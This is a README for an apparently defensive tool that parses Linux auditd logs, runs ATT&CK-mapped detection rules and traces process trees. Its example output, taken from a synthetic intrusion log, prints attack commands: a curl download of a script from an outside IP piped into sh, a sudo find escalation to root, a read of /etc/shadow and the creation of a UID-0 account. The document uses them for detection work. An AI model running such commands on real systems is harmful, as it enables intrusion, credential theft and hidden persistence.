# linux-hunt

linux-hunt is a small tool for finding attacker activity in Linux auditd logs.

auditd is the Linux kernel's audit system. You give it rules, such as "log
every program that runs" or "log every write to /etc/passwd", and it writes
what happened to `/var/log/audit/audit.log`. The raw log is hard to read. One
action is spread over several lines, and parts of it are hex-encoded.

linux-hunt does three things:

1. It parses the log by joining the lines for each event and decoding the
   hex, syscall numbers and socket addresses.
2. It runs detection rules written in YAML, in the style of Sigma. There
   are 8 rules, each mapped to a MITRE ATT&CK technique.
3. It traces a process. Given a process ID, it shows the parent processes,
   the child processes and a timeline, with alerts marked on the timeline.

## Example

The repo includes a test log of a simulated intrusion. An attacker gets in
through a web app, becomes root and sets up persistence.

```
$ linux-hunt detect tests/fixtures/intrusion.log
28 events, 8 rules, 10 alerts

[HIGH    ] LH-005 Download piped straight into a shell
           2026-12-07 15:02:00.211Z pid=2101 auid=4294967295 exe=/usr/bin/dash
           sh -c curl -s http://198.51.100.23/x.sh | sh
...
```

```
$ linux-hunt trace tests/fixtures/intrusion.log --pid 2104
Ancestry (oldest first):
  [900] /usr/bin/python3 /srv/app/app.py
     [2101] sh -c curl -s http://198.51.100.23/x.sh | sh
        [2103] sh

Process tree from target:
  └─ [2104] bash -i  ◀ target
     ...
     └─ [2113] sudo find . -exec /bin/sh -p \; -quit
        └─ [2114] find . -exec /bin/sh -p \; -quit
           └─ [2115] /bin/sh -p
              ├─ [2120] cat /etc/shadow
              ├─ [2121] useradd -o -u 0 -g 0 -M -s /bin/bash sysupd
              ...
```

The trace shows how the attack went. The web app ran a shell, the shell
downloaded a script, and the script opened a reverse shell. The attacker then
used a sudo rule for `find` to get root. Every event has `auid=4294967295`,
which means no user logged in, so the attacker came in through a service.

Linux reuses process IDs, so the tracer separates two different processes
that had the same PID.

## Rules

| Rule | ATT&CK | Detects |
|---|---|---|
| LH-001 | T1053.003 | Cron job created or changed |
| LH-002 | T1136.001 | New account with UID 0 |
| LH-003 | T1070.003 | Shell history deleted |
| LH-004 | T1059.004 | Reverse shell |
| LH-005 | T1105 | `curl` or `wget` piped into a shell |
| LH-006 | T1098.004 | SSH `authorized_keys` changed |
| LH-007 | T1003.008 | `/etc/shadow` read by an unusual program |
| LH-008 | T1548.001, T1548.003 | Setuid bit set, or sudoers changed outside visudo |

Each rule file lists its known false positives and ways around it.

## Running it

```bash
python -m venv .venv
.venv\Scripts\activate          # on Linux/macOS: . .venv/bin/activate
pip install -e ".[dev]"
pytest -q

linux-hunt rules
linux-hunt detect tests/fixtures/intrusion.log
linux-hunt trace tests/fixtures/intrusion.log --pid 2104
```

On a real machine, point it at `/var/log/audit/audit.log`. The audit rules
and setup scripts for a test VM are in `lab/`.

## Testing

Each rule has its own attack log. A test checks that the rules raise exactly
the expected alerts on it, with none missing and no extras. A separate log of
normal admin activity must produce zero alerts. CI runs the tests on every
push.

## Limitations

- The test logs are synthetic. I generated them in auditd's format with
  `lab/synth_fixtures.py`. Recording real logs from a VM is the next step.
- Each rule looks at one event at a time, so it can't detect sequences like
  "curl, then sh, from the same parent".
- It only knows x86_64 syscall names.
- It keeps the whole log in memory, which is fine for lab-sized logs.
- If a process's parent dies, the tracer splits that process in two.
